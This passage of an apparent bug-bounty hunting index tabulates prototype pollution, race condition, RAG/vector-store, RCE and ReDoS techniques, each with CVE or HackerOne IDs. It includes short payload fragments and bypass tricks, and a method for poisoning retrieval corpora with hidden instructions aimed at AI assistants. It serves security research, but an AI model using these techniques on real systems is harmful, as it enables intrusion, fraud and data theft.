| lodash set/setWith PP | __proto__[test] path | hunt-prototype-pollution.md → Disclosed Report Citations | H1 #864701 |
| constructor.prototype isAdmin bypass | _.set constructor.prototype.isAdmin | hunt-prototype-pollution.md → Bypass Techniques | H1 #841380 |
| lodash merge PP | constructor.prototype via merge | hunt-prototype-pollution.md → Common Root Causes | CVE-2018-16487, H1 #380873 |
| just-extend PP | shallow extend copies __proto__ | hunt-prototype-pollution.md → Disclosed Report Citations | CVE-2018-16489, H1 #430291 |
| mergify/upmerge PP | ecosystem merge helpers | hunt-prototype-pollution.md → Disclosed Report Citations | H1 #439098, H1 #439120 |
| i18next resource merge PP | addResourceBundle/missingKeyHandler | hunt-prototype-pollution.md → Disclosed Report Citations | H1 #968355 |
| extend-merge PP | shallow+deep extend | hunt-prototype-pollution.md → Disclosed Report Citations | H1 #878339 |
| @firebase/util deepExtend PP | SDK utilities in scope | hunt-prototype-pollution.md → Disclosed Report Citations | H1 #1001218 |
| console.table PP | Node core API no own-property guard | hunt-prototype-pollution.md → Disclosed Report Citations | CVE-2022-21824, H1 #1431042 |
| json spaces / status oracle | non-destructive server-side confirmation | hunt-prototype-pollution.md → Step-by-Step Hunting Methodology | - |
| NODE_OPTIONS environ RCE | --require /proc/self/environ + env var | hunt-prototype-pollution.md → Payload & Detection Patterns | CVE-2019-7609 |
| fork execArgv --eval RCE | pollute execArgv | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| spawn shell+input RCE | execSync reads input from stdin | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| Kibana require gadget | require.main reaches attacker value | hunt-prototype-pollution.md → Payload & Detection Patterns | CVE-2023-31414 |
| Kibana nodemailer gadget | nodemailer config | hunt-prototype-pollution.md → Payload & Detection Patterns | CVE-2023-31415 |
| auth bypass isAdmin prototype | pollute isAdmin/role/verified | hunt-prototype-pollution.md → Real Impact Examples | - |
| content-type pollution XSS | res.send emits attacker HTML | hunt-prototype-pollution.md → Bypass Techniques | - |
| __pro[]to__ filter bypass | sanitizer strips [] before check | hunt-prototype-pollution.md → Bypass Techniques | - |
| JSON duplicate-key PP | {"__proto__":1,"__proto__":{...}} | hunt-prototype-pollution.md → Bypass Techniques | - |
| dotted key path split PP | __proto__.polluted as single key split later | hunt-prototype-pollution.md → Bypass Techniques | CVE-2026-48714 |
| Boolean/String/Array.prototype | filters only guard Object.prototype | hunt-prototype-pollution.md → Bypass Techniques | - |
| Electron renderer PP RCE | IPC/require leak; Figma errorHandler chain | hunt-prototype-pollution.md → Real Impact Examples | - |
| MS Teams file read | Electron local file read | hunt-prototype-pollution.md → Real Impact Examples | CVE-2021-39184 |
| process-wide DoS toString | toString/valueOf string crashes Express | hunt-prototype-pollution.md → Real Impact Examples | - |

---

## Race Condition

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| HTTP/2 single-packet last-byte sync | one-time action; h2 ALPN; Turbo Intruder BURP2 | hunt-race-condition.md → Payload & Detection Patterns | DEF CON 31 |
| Flatt first-sequence-sync N>30 | PIN/OTP brute inside rate-limit window | hunt-race-condition.md → Payload & Detection Patterns | - |
| HTTP/3 Single Datagram Attack | Alt-Svc h3; h2 races stop landing | hunt-race-condition.md → Payload & Detection Patterns | - |
| HTTP/3 QPACK blocked streams | h3 origin; stochastic race → deterministic | hunt-race-condition.md → Payload & Detection Patterns | - |
| h2.cl multi-frame race | FE h2 BE h1 CDN+origin | hunt-race-condition.md → Payload & Detection Patterns | - |
| OAuth2 authorization-code token-minting | N parallel /oauth/token one code | hunt-race-condition.md → Disclosed Report Citations | H1 #55140 |
| OAuth2 refresh-token reuse pair growth | refresh reuse grows pairs; revoke kills one | hunt-race-condition.md → Real Impact Examples | H1 #55140 |
| coupon/promo double-redemption | redeem POST concurrent before consumed flag | hunt-race-condition.md → Disclosed Report Citations | H1 #157996 |
| survey credit granted twice | onboarding credit no one-per-user guard | hunt-race-condition.md → Disclosed Report Citations | H1 #165570 |
| loyalty first-time reward N× | /loyalty/claim race | hunt-race-condition.md → Disclosed Report Citations | H1 #331940 |
| gift-card multi-redemption | Turbo Intruder 30/30 one card balance | hunt-race-condition.md → Disclosed Report Citations | H1 #759247 |
| free-trial race extend | promo-accept race | hunt-race-condition.md → Disclosed Report Citations | H1 #1037430 |
| commercial trial multi-grant | POST /trial/ race quota bypass | hunt-race-condition.md → Disclosed Report Citations | H1 #1087188 |
| report-feedback partial fulfillment | once-per-report check-then-act | hunt-race-condition.md → Disclosed Report Citations | H1 #1132171 |
| data-credit transfer duplicate | POST transfer_dc race | hunt-race-condition.md → Disclosed Report Citations | H1 #974892 |
| faucet double-mint coins_max | Go map read-modify-write unsynced | hunt-race-condition.md → Disclosed Report Citations | H1 #1438052 |
| retest double-payout real money | confirm retest non-atomic pay | hunt-race-condition.md → Real Impact Examples | H1 #429026 |
| IAP verify_purchase replay | same transaction_id N× parallel | hunt-race-condition.md → Disclosed Report Citations | H1 #801743 |
| upvote inflation multi-thread | POST votes multi-threaded | hunt-race-condition.md → Disclosed Report Citations | H1 #146845, H1 #152717, H1 #183837 |
| CTF flag race points | flag-submit Race The Web multithread | hunt-race-condition.md → Disclosed Report Citations | H1 #454949 |
| social follow race 201 | gated Turbo Intruder concurrentConnections=30 | hunt-race-condition.md → Disclosed Report Citations | H1 #927384, H1 #1566017 |
| invite accepted twice | two browsers accept near-simultaneous | hunt-race-condition.md → Disclosed Report Citations | H1 #119354 |
| plan-limit create race | create-location parallel past plan-max | hunt-race-condition.md → Disclosed Report Citations | H1 #413759 |
| claimCredential GraphQL race | 22 racing claims different credential set | hunt-race-condition.md → Disclosed Report Citations | H1 #488985 |
| group join irremovable member | parallel post_join duplicate membership rows | hunt-race-condition.md → Disclosed Report Citations | H1 #604534, H1 #1540969 |
| team-invite duplicate rows | gated Turbo 30/100 team/memberships | hunt-race-condition.md → Disclosed Report Citations | H1 #1285538 |
| refund-on-cancel infinite invite | cancel refund + race | hunt-race-condition.md → Disclosed Report Citations | H1 #1460373 |
| quota plan limit bypass | parallel create past quota check | hunt-race-condition.md → Disclosed Report Citations | H1 #1913309, H1 #2616045, H1 #3104355 |
| org-name uniqueness race | non-atomic pre-check no DB UNIQUE | hunt-race-condition.md → Disclosed Report Citations | H1 #3248712 |
| authEmail bomb race | requestAuthEmail check-then-act | hunt-race-condition.md → Disclosed Report Citations | H1 #1293377 |
| email-change OTP shared race | two concurrent changes same OTP | hunt-race-condition.md → Disclosed Report Citations | H1 #3020733 |
| password-reset token shared race | parallel resets different accounts same token | hunt-race-condition.md → Gate 0 Validation | - |
| postMessage success forge race | Marketo followUpUrl no origin check | hunt-race-condition.md → Disclosed Report Citations | H1 #381356 |
| import filename-collision TOCTOU | original_filename no unique suffix async job | hunt-race-condition.md → Disclosed Report Citations | H1 #214028 |
| SUID check-then-exec LPE | sibling console validation then exec | hunt-race-condition.md → Disclosed Report Citations | H1 #1251464 |
| curl stat→fopen symlink TOCTOU | cookie-jar/HSTS fallback write | hunt-race-condition.md → Disclosed Report Citations | CVE-2023-32001, H1 #2039870 |
| curl SFTP resume append TOCTOU | STAT then non-truncating OPEN | hunt-race-condition.md → Disclosed Report Citations | H1 #3432833 |
| curl TLS trust-anchor H2 reuse MitM | CA validated once reused streams | hunt-race-condition.md → Disclosed Report Citations | H1 #3335085 |
| Flash worker ByteArray double-free | two Workers race clear() | hunt-race-condition.md → Disclosed Report Citations | CVE-2014-0574, H1 #37240 |
| libcurl connect-pool UAF | CURL_LOCK_DATA_CONNECT two threads | hunt-race-condition.md → Disclosed Report Citations | H1 #724134 |
| libcurl threaded resolver race | concurrent getaddrinfo shared state | hunt-race-condition.md → Disclosed Report Citations | H1 #1019457 |
| libcurl sigjmp_buf segfault | global curl_jmpenv multi-thread | hunt-race-condition.md → Disclosed Report Citations | H1 #1929597, H1 #1990421 |
| libcurl SOCKS5 gss_context race | static gss_ctx_id_t no mutex | hunt-race-condition.md → Disclosed Report Citations | H1 #3356088 |
| libcurl lock-release-before-free | url_move_hostname free after unlock | hunt-race-condition.md → Disclosed Report Citations | H1 #3638715 |
| Burp response-buffer scramble | Content-Length negative concurrent release | hunt-race-condition.md → Disclosed Report Citations | H1 #187134 |
| email-change ATO race | two email-change requests both tokens | hunt-race-condition.md → Real Impact Examples | - |
| rate-limit check-before-count bypass | simultaneous all pass before counted | hunt-race-condition.md → Bypass Techniques | - |
| idempotency-key race | server reuses token; uniqueness check race | hunt-race-condition.md → Bypass Techniques | - |
| distributed lock multi-server | in-process locks not shared across app servers | hunt-race-condition.md → Bypass Techniques | - |
| microservice TOCTOU validate-execute | Service A validates Service B executes | hunt-race-condition.md → Common Root Causes | - |
| async job eligibility race | check sync fulfill async gap | hunt-race-condition.md → Common Root Causes | - |
| cache has-voted stale false | cache miss window first write unpropagated | hunt-race-condition.md → Common Root Causes | - |

---

## RAG / Vector Store

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| persistent corpus poisoning | upload doc hidden instruction; second clean session retrieves | hunt-rag-vector.md → Step-by-Step Hunting Methodology | H1 #3101986 |
| ingestion-gate privilege bypass | low-priv uploads into Admin/Builder-restricted folders | hunt-rag-vector.md → Step-by-Step Hunting Methodology | H1 #3101986 |
| cross-tenant vector-store IDOR | app-layer tenant check only; vector DB unscoped | hunt-rag-vector.md → Step-by-Step Hunting Methodology | H1 #3577145 |
| namespace/tenant_id param tampering | client-supplied scope in chat/search API | hunt-rag-vector.md → Bypass Techniques | H1 #3577145 |
| custom-permission deny not enforced | API credentials bypass chat-agent deny | hunt-rag-vector.md → Real Impact Examples | H1 #3577145, AWS-2026-005 |
| unauthenticated vector-DB corpus read | Chroma :8000 / Qdrant :6333 / Weaviate :8080 no auth | hunt-rag-vector.md → Step-by-Step Hunting Methodology | - |
| ChromaDB pre-auth RCE | malicious model repo + trust_remote_code | hunt-rag-vector.md → Disclosed Report Citations | CVE-2026-45829 |
| Milvus proxy auth bypass | unauthenticated full admin | hunt-rag-vector.md → Disclosed Report Citations | CVE-2025-64513 |
| Milvus predictable-token bypass | TCP 9091 /expr etcd.rootPath | hunt-rag-vector.md → Disclosed Report Citations | CVE-2026-26190 |
| AnythingLLM QdrantApiKey leak | /api/setup-complete unauthenticated | hunt-rag-vector.md → Disclosed Report Citations | CVE-2026-24477 |
| Flowise upsert-history config leak | /api/v1/upsert-history across tenants | hunt-rag-vector.md → Disclosed Report Citations | CVE-2026-70473 |
| Qdrant snapshot path traversal | snapshot REST upload/recovery | hunt-rag-vector.md → Disclosed Report Citations | CVE-2024-3078, CVE-2024-2221, CVE-2024-3829, CVE-2024-3584 |
| Qdrant /logger file append | on_disk.log_file attacker-controlled | hunt-rag-vector.md → Disclosed Report Citations | CVE-2026-25628 |
| Weaviate backup-restore path traversal | backup-restore arbitrary file create | hunt-rag-vector.md → Disclosed Report Citations | CVE-2025-67818 |
| Langflow knowledge-bases traversal | POST /api/v1/knowledge_bases | hunt-rag-vector.md → Disclosed Report Citations | CVE-2026-42867 |
| source-text metadata leakage | sources/similar blocks expose raw chunk text | hunt-rag-vector.md → Step-by-Step Hunting Methodology | - |
| retrieval hijack SEO poisoning | volume+phrasing overlap dominate top-k | hunt-rag-vector.md → Step-by-Step Hunting Methodology | - |
| embedding surface maximization | filler terms widen chunk retrieval | hunt-rag-vector.md → Step-by-Step Hunting Methodology | - |
| sequential document-ID guessing | integer IDs cross-tenant enumeration | hunt-rag-vector.md → Bypass Techniques | - |
| Stripo cross-tenant data access | deleted project AI Hub campaign | hunt-rag-vector.md → Disclosed Report Citations | H1 #3459285 |
| Qdrant buffer-overflow DoS | chunked_vectors.rs | hunt-rag-vector.md → Disclosed Report Citations | CVE-2023-38975 |

---

## RCE

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| SSI exec/include injection | .shtml/.stm SSI directives; user input in parsed files | hunt-rce.md → SSI Injection (Server-Side Includes) | - |
| Drupal form-API array injection | #post_render callback keys; user/password endpoint | hunt-rce.md → Payload & Detection Patterns | CVE-2018-7600, H1 #1063256 |
| Struts2 OGNL multipart Content-Type | S2-045; getExcludedPackageNames().clear() | hunt-rce.md → Payload & Detection Patterns | CVE-2017-5638, H1 #1070532 |
| Confluence OGNL unicode quotes | \u0027 escapes single-quote filters | hunt-rce.md → Payload & Detection Patterns | CVE-2021-26084, H1 #1327701 |
| PrimeFaces DynamicContent EL | AES key "primefaces"; pfdrid/sc | hunt-rce.md → Payload & Detection Patterns | CVE-2017-1000486, H1 #1067291 |
| Liferay jsonws param-name gadget | +defaultData:c3p0 in param name | hunt-rce.md → Payload & Detection Patterns | CVE-2020-7961, H1 #2742457 |
| Drupal array-key SQLi | expandArguments placeholder collision | hunt-rce.md → Payload & Detection Patterns | CVE-2014-3704, H1 #31756 |
| exposed Groovy script console | /_script String.execute() | hunt-rce.md → Payload & Detection Patterns | H1 #1125329 |
| Solr Velocity template RCE | wt=velocity v.template.custom | hunt-rce.md → Payload & Detection Patterns | CVE-2019-17558, H1 #822002 |
| Solr DataImportHandler RCE | Config-API unauth DIH update | hunt-rce.md → Known-CVE Product Chains | CVE-2019-0193, H1 #962013 |
| Smarty {php} tags | Smarty engine php enabled | hunt-rce.md → Payload & Detection Patterns | H1 #164224 |
| Liquid Drop introspection | to_yaml/systemu methods dump | hunt-rce.md → Payload & Detection Patterns | H1 #98259 |
| kramdown Rouge const_get require | syntax_highlighter_opts driver path | hunt-rce.md → Payload & Detection Patterns | H1 #1125425 |
| WikiCloth Lua pcall(loadstring) | gitlab wiki lua sandbox | hunt-rce.md → Payload & Detection Patterns | H1 #1401444 |
| Fastify EJS raw RCE | reply.view({raw}) | hunt-rce.md → Payload & Detection Patterns | H1 #3122019 |
| Redis Sawyer to_s command injection | bytesize CRLF; Sidekiq class_eval | hunt-rce.md → Payload & Detection Patterns | H1 #1672388 |
| GitLab export auth_token leak | project_members authentication_token | hunt-rce.md → Payload & Detection Patterns | H1 #158330 |
| symlink-in-tar export file read | parser error-echo full file; secret_key_base | hunt-rce.md → Payload & Detection Patterns | H1 #178152 |
| PHP dynamic method dispatch | $wizard->$action from POST | hunt-rce.md → Payload & Detection Patterns | H1 #145343 |
| null-byte extension split upload | poc.asp\0.png | hunt-rce.md → Payload & Detection Patterns | H1 #2054184 |
| Airflow BashOperator injection | trigger config source_location/run_id | hunt-rce.md → Payload & Detection Patterns | H1 #3217840, H1 #1776476 |
| phpunit eval-stdin RCE | vendor path under webroot | hunt-rce.md → Payload & Detection Patterns | CVE-2017-9841, H1 #820146 |
| code-gen single-quote escape gap | Copy as Node Request | hunt-rce.md → Payload & Detection Patterns | H1 #1167530 |
| JS eval-sandbox constructor escape | notevil process.mainModule | hunt-rce.md → Payload & Detection Patterns | H1 #809012 |
| Rails redirect_to array _url | params[] calls public *_url methods | hunt-rce.md → Payload & Detection Patterns | H1 #1106652 |
| BI export filename webshell | rdExportFilename .aspx | hunt-rce.md → Payload & Detection Patterns | H1 #1072832 |
| Open3.popen3 string injection | string vs array args | hunt-rce.md → Payload & Detection Patterns | H1 #1609965 |
| git --output= flag injection | ref starts with -- | hunt-rce.md → Payload & Detection Patterns | H1 #658013 |
| Maven registry path traversal | %2e%2e writes authorized_keys | hunt-rce.md → Payload & Detection Patterns | H1 #733072 |
| GraphicsMagick -write arg injection | unescaped space beats escapeshellcmd | hunt-rce.md → Payload & Detection Patterns | H1 #212696 |
| ImageMagick MVG delegate | image over backticks | hunt-rce.md → Payload & Detection Patterns | H1 #135072 |
| ImageTragick %pipe% | %!PS renamed .gif | hunt-rce.md → Payload & Detection Patterns | CVE-2016-3714, H1 #402362 |
| ImageMagick MSL SVG write | xlink:href msl: overwrite PHP | hunt-rce.md → Payload & Detection Patterns | H1 #1838674 |
| Ghostscript %pipe% | PostScript renamed extension | hunt-rce.md → Payload & Detection Patterns | CVE-2017-8291, H1 #365271 |
| ExifTool DjVu qx{} | .djvu renamed .jpg | hunt-rce.md → Payload & Detection Patterns | H1 #1154542 |
| Juniper PHPRC env injection | ?PHPRC=/dev/fd/0 | hunt-rce.md → Payload & Detection Patterns | CVE-2023-36845, H1 #2182202 |
| Concrete5 sendmail -f | sender email concatenated | hunt-rce.md → Payload & Detection Patterns | H1 #59663 |
| env-var NAME injection | keys unescaped values escaped | hunt-rce.md → Payload & Detection Patterns | H1 #2221404 |
| Nextcloud unrar quote breakout | nameOfFile double-quote | hunt-rce.md → Payload & Detection Patterns | H1 #546753 |
| curl wrapper -o file:// | metachar filter allows curl flags | hunt-rce.md → Payload & Detection Patterns | H1 #973386 |
| curl --engine .so load | constructor static init | hunt-rce.md → Payload & Detection Patterns | H1 #3293801 |
| curl MQTT fake CONNACK | PUBACK accepted as CONNACK | hunt-rce.md → Payload & Detection Patterns | H1 #3712343 |
| libcurl SFTP POSTQUOTE traversal | ../ outside jail | hunt-rce.md → Payload & Detection Patterns | H1 #3293177 |
| WordPress thumb unlink | attachment metadata | hunt-rce.md → Payload & Detection Patterns | H1 #291878 |
| WordPress wp_mkdir_p chmod | upload_path traversal | hunt-rce.md → Payload & Detection Patterns | H1 #436928 |
| SCM clone submodule RCE | crafted submodule URL | hunt-rce.md → Payload & Detection Patterns | CVE-2017-1000117, H1 #260005 |
| Rails constantize SQLite3 extension | type=.constantize.new(*args) | hunt-rce.md → Payload & Detection Patterns | H1 #908072 |
| Rails constantize RDoc gadget | extra_doc_dirs Marshal.load | hunt-rce.md → Payload & Detection Patterns | H1 #2438265 |
| WebLogic XMLDecoder sleep oracle | Thread.sleep 12000 timing | hunt-rce.md → Payload & Detection Patterns | CVE-2017-10271, H1 #576887 |
| JBoss EJBInvoker deser | fake cmd.exe file-not-found | hunt-rce.md → Payload & Detection Patterns | H1 #153026 |
| PeopleSoft monitor deser | /monitor raw serialized | hunt-rce.md → Payload & Detection Patterns | CVE-2017-10366, H1 #329376 |
| PeopleSoft PSIGW Axis deploy | XXE → AdminService Deploy | hunt-rce.md → Payload & Detection Patterns | CVE-2017-3548, H1 #710654 |
| DNNPersonalization cookie XML | ObjectDataProvider WriteFile | hunt-rce.md → Payload & Detection Patterns | CVE-2017-9822, H1 #2762119 |
| Telerik RadAsyncUpload DLL | RAU crypto version grind | hunt-rce.md → Payload & Detection Patterns | CVE-2019-18935, H1 #1174185 |
| Ruby Bundler Marshal RCE | malicious gem dependencies marshal | hunt-rce.md → Payload & Detection Patterns | H1 #1119120 |
| RubyGems checksums YAML.load | read_checksums | hunt-rce.md → Payload & Detection Patterns | H1 #274990 |
| PHP GMP type confusion | C:"GMP" int overwrite | hunt-rce.md → Payload & Detection Patterns | H1 #198734 |
| PHP Monolog gadget | FingersCrossedHandler cookie | hunt-rce.md → Payload & Detection Patterns | H1 #2248328 |
| PHP Swift POP file write | SendmailTransport FileByteStream | hunt-rce.md → Payload & Detection Patterns | H1 #562335 |
| Rails ActiveStorage Marshal | DeprecatedInstanceVariableProxy ERB | hunt-rce.md → Payload & Detection Patterns | H1 #473888 |
| Rails secret_key_base CookieStore | leaked secret signed cookie | hunt-rce.md → Payload & Detection Patterns | H1 #134321 |
| Rails SQLite3Adapter Marshal chain | DeprecatedInstanceVariableProxy connect! | hunt-rce.md → Payload & Detection Patterns | - |
| Django cache unpickle | DatabaseCache/Redis poisoned row | hunt-rce.md → Payload & Detection Patterns | H1 #1415436 |
| RDoc .rdoc_options YAML | Gem::Installer universal gadget | hunt-rce.md → Payload & Detection Patterns | CVE-2024-27281, H1 #2438265 |
| PyYAML yaml.load | no Loader=SafeLoader | hunt-rce.md → Payload & Detection Patterns | H1 #2467232 |
| PHP __toString XXE gadget | unserialize → parser | hunt-rce.md → Payload & Detection Patterns | H1 #415501 |
| Tomcat partial PUT session | CVE-2025-24813 | hunt-rce.md → Payload & Detection Patterns | CVE-2025-24813, H1 #3031518 |
| Kafka Connect JNDI JAAS | sasl.jaas.config JndiLoginModule | hunt-rce.md → Payload & Detection Patterns | H1 #1529790 |
| Flink Nashorn RCE | entry-class programArg | hunt-rce.md → Payload & Detection Patterns | H1 #1418891 |
| Jolokia jvmtiAgentLoad | SQLite BLOB agent JAR | hunt-rce.md → Payload & Detection Patterns | H1 #1547877 |
| OpenAM jato.pageSession deser | pre-auth Click1 ysoserial | hunt-rce.md → Payload & Detection Patterns | CVE-2021-35464, H1 #1248052 |
| Rails wildcard *action traversal | implicit render CVE-2014-0130 | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | CVE-2014-0130 |
| Express render options injection | settings[view options] outputFunctionName | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | CVE-2022-29078 |
| actionpack cache_path traversal | URL-encoded escape to app/views | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #519220 |
| ExpressionEngine zip import PHP | failed import cache dir | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #236607 |
| Nextcloud zip-slip | extractHere.php | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #765291 |
| federated-share copy blacklist bypass | copyFromStorage skips filter | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #228825 |
| SCORM zip webshell | imsmanifest aspx | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #1122791 |
| WordPress articulate zip | uploads articulate_uploads | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #696198 |
| Nextcloud datadirectory webroot | default data path | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #678727 |
| Nexus Startup folder write | overrideLocalStorageUrl | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #683965 |
| autostart persistence write | Startup/.bashrc/cron.d/LaunchAgents | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #3712279 |
| Concrete5 log php webshell | parameter omission | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #841947 |
| Concrete5 update MITM | HTTP manifest direct_download_url | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #982130 |
| Concrete5 design-dialog LFI | bFilename include | hunt-rce.md → Payload & Detection Patterns → File-Write → Webshell Patterns | H1 #1102067 |
| Electron process_wrap spawn | img onerror eval | hunt-rce.md → Electron & Desktop-Client RCE | H1 #291539 |
| Electron openExternal NFS/SMB | file:// remote share | hunt-rce.md → Electron & Desktop-Client RCE | H1 #276031 |
| Electron smb:// blocklist bypass | .desktop Exec | hunt-rce.md → Electron & Desktop-Client RCE | H1 #924151 |
| Electron RegExp.prototype monkey-patch | preload URL filter bypass | hunt-rce.md → Electron & Desktop-Client RCE | H1 #843171 |
| window.open nodeIntegration UNC | feature-string injection | hunt-rce.md → Electron & Desktop-Client RCE | H1 #943725 |
| BrowserWindow nodeIntegration reopen | CSP bypass | hunt-rce.md → Electron & Desktop-Client RCE | H1 #783877 |
| WinSCP proxy-command RCE | sftp:// x-proxytelnetcommand | hunt-rce.md → Electron & Desktop-Client RCE | H1 #1078002 |
| headless Chromium no-sandbox | report renderer | hunt-rce.md → Electron & Desktop-Client RCE | H1 #1168765 |
| macOS .terminal no quarantine | CommandString plist | hunt-rce.md → Electron & Desktop-Client RCE | H1 #470637 |
| Content-Disposition lib overwrite | ../ native .so | hunt-rce.md → Electron & Desktop-Client RCE | H1 #1377748 |
| Flash SOME plugin install | ExternalInterface target | hunt-rce.md → Electron & Desktop-Client RCE | H1 #134738 |
| Malstaller HKCU hijack | Software\Classes scheme command | hunt-rce.md → Electron & Desktop-Client RCE | H1 #165969 |
| same-origin iframe plugin-editor | stored XSS → file write | hunt-rce.md → Known-CVE Product Chains | H1 #263109 |
| php-fpm %0a underflow | fastcgi_split_pathinfo | hunt-rce.md → Known-CVE Product Chains | CVE-2019-11043, H1 #722327 |
| Pulse Secure traversal creds | LMDB plaintext 2FA bypass | hunt-rce.md → Known-CVE Product Chains | CVE-2019-11510, H1 #591295 |
| Confluence _template file:// | macro preview | hunt-rce.md → Known-CVE Product Chains | H1 #538771 |
| SharePoint XAML deser | picker.aspx hiddenSpanData | hunt-rce.md → Known-CVE Product Chains | CVE-2019-0604, H1 #534630 |
| Crowd pdkinstall upload | unauth jar | hunt-rce.md → Known-CVE Product Chains | CVE-2019-11580, H1 #632721 |
| Pentaho BeanShell | .prpt default admin/password | hunt-rce.md → Known-CVE Product Chains | H1 #1677047 |
| Grafana SMTP CRLF stanza | renderer-cmd-prefix | hunt-rce.md → Known-CVE Product Chains | H1 #1200647 |
| ownCloud antivirus path | clamscan path PHP interpreter | hunt-rce.md → Known-CVE Product Chains | H1 #903872 |
| Portainer default creds | admin:password container exec | hunt-rce.md → Known-CVE Product Chains | H1 #1332433 |
| ingress-nginx path injection | log_format escape=none Lua | hunt-rce.md → Known-CVE Product Chains | H1 #1620702 |
| Apache alias path traversal | 2.4.49/2.4.50 cgi-bin | hunt-rce.md → Known-CVE Product Chains | CVE-2021-41773, CVE-2021-42013 |
| Apache patch-bypass encoding | %%32%65 double decode | hunt-rce.md → Known-CVE Product Chains | H1 #1404731 |
| GH Actions pull_request_target | fork PR checkout with secrets | hunt-rce.md → Known-CVE Product Chains | H1 #3619287 |
| unclaimed S3 install squat | NoSuchBucket claim | hunt-rce.md → Known-CVE Product Chains | H1 #399166 |
| Log4Shell URL-encoded JNDI | ${hostName} DNS marker | hunt-rce.md → Known-CVE Product Chains | - |
| Rails webconsole IPv6 bypass | 0000::1 parser differential | hunt-rce.md → Payload & Detection Patterns → Detection & Oracle Signals | H1 #44513 |
| openssl_verify truthy -1 | error treated as pass | hunt-rce.md → Payload & Detection Patterns → Detection & Oracle Signals | H1 #236552 |
| LD_LIBRARY_PATH empty CWD | Snapcraft planted libc | hunt-rce.md → Payload & Detection Patterns → Detection & Oracle Signals | CVE-2020-27348, H1 #1073202 |
| JVM OnOutOfMemoryError persist | .vmoptions write | hunt-rce.md → Payload & Detection Patterns → Detection & Oracle Signals | H1 #1274695 |
| temp-dir webshell uniqid brute | timeout-before-destruct | hunt-rce.md → Payload & Detection Patterns → Detection & Oracle Signals | H1 #1350444 |
| Squid oversized Host overflow | vhost reverse-proxy | hunt-rce.md → Payload & Detection Patterns → Detection & Oracle Signals | CVE-2020-8517, H1 #778610 |
| SSRF IMDS Lambda invoke | Capital One pattern | hunt-rce.md → Chains & Compositions (Senior Hunting) | - |
| SQLi COPY FROM PROGRAM | Postgres pg_read_server_files | hunt-rce.md → Chains & Compositions (Senior Hunting) | - |
| PP child_process.spawn | shell/NODE_OPTIONS pollution | hunt-rce.md → Chains & Compositions (Senior Hunting) | CVE-2018-16487 |
| ViewState machineKey ToolShell | unencrypted VIEWSTATE | hunt-rce.md → Chains & Compositions (Senior Hunting) | CVE-2025-53771 |
| XXE expect:// stream | PHP expect extension | hunt-rce.md → Chains & Compositions (Senior Hunting) | H1 #347139 |
| deserialization cache poison | CookieStore/DatabaseCache write | hunt-rce.md → Chains & Compositions (Senior Hunting) | - |
| admin config CRLF exec | SMTP/log destination renderer args | hunt-rce.md → Chains & Compositions (Senior Hunting) | - |
| LogPoint 6-bug chain | SSRF secret + static PAK eval | hunt-rce.md → Chains & Compositions (Senior Hunting) | CVE-2024-48951 |
| Sitecore cache poison RCE | AddToCache Base64ToObject | hunt-rce.md → Chains & Compositions (Senior Hunting) | CVE-2025-53693, CVE-2025-53691 |
| trusted-import validation skip | export decrypt modify re-encrypt import | hunt-rce.md → Common Root Causes | CVE-2024-48952 |
| Shell metachar filter bypass | $IFS encodings | hunt-rce.md → Bypass Techniques | - |
| OGNL unicode escape | \u0027 single-quote bypass | hunt-rce.md → Bypass Techniques | - |
| Logger patched constructor survey | SQLite3 extensions still live | hunt-rce.md → Bypass Techniques | - |
| Rocket.Chat $where JS oracle | reset token + TOTP leak | hunt-rce.md → Disclosed Report Citations | H1 #1130874 |
| Ivanti EPM base64 cookie | c=base64 phpinfo | hunt-rce.md → Disclosed Report Citations | CVE-2021-44529, H1 #1624172 |

---

## ReDoS

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Rack multipart Content-Disposition BROKEN_QUOTED | multipart POST body header; body-embedded bypasses header-size limits | hunt-redos.md → Disclosed Report Citations | H1 #1627159 |
| Rack Range header parsing | streaming/file-serving; public dirs | hunt-redos.md → Disclosed Report Citations | H1 #2012121, CVE-2022-44570 |
| Rack Content-Disposition regex | multipart bodies; all Rails apps | hunt-redos.md → Disclosed Report Citations | H1 #2012122, CVE-2022-44571 |
| Rack RFC2183 boundary regex | Ruby ≥3.2 memoization does NOT help | hunt-redos.md → Disclosed Report Citations | H1 #2012125, CVE-2022-44572 |
| ActiveSupport String#underscore | titleize/tableize/foreign_key inherit | hunt-redos.md → Disclosed Report Citations | H1 #2012131, CVE-2023-22796 |
| Rails GlobalID model-name URI | ActiveJob + GraphQL Ruby user input → GlobalID | hunt-redos.md → Disclosed Report Citations | H1 #2012135, CVE-2023-22799 |
| ActiveRecord Money OID quadratic | \D* overlapping [\d,]+ | hunt-redos.md → Disclosed Report Citations | H1 #1023899 |
| Django locale treated as regex | localized pages; crafted regex string | hunt-redos.md → Disclosed Report Citations | H1 #1746098, CVE-2022-36359 |
| Django Truncator.words truncatewords_html | '<'*65535 | hunt-redos.md → Disclosed Report Citations | H1 #2402193, CVE-2024-27351 |
| Django urlize repeated '.;' | large user-controlled strings | hunt-redos.md → Disclosed Report Citations | H1 #2795558, H1 #2881639 |
| Rack Accept / Forwarded header parse | crafted headers; advisory 84942 | hunt-redos.md → Disclosed Report Citations | H1 #2446433 |
| Rack Content-Type media-type parser | sibling of Accept/Forwarded; advisory 84941 | hunt-redos.md → Disclosed Report Citations | H1 #2446437 |
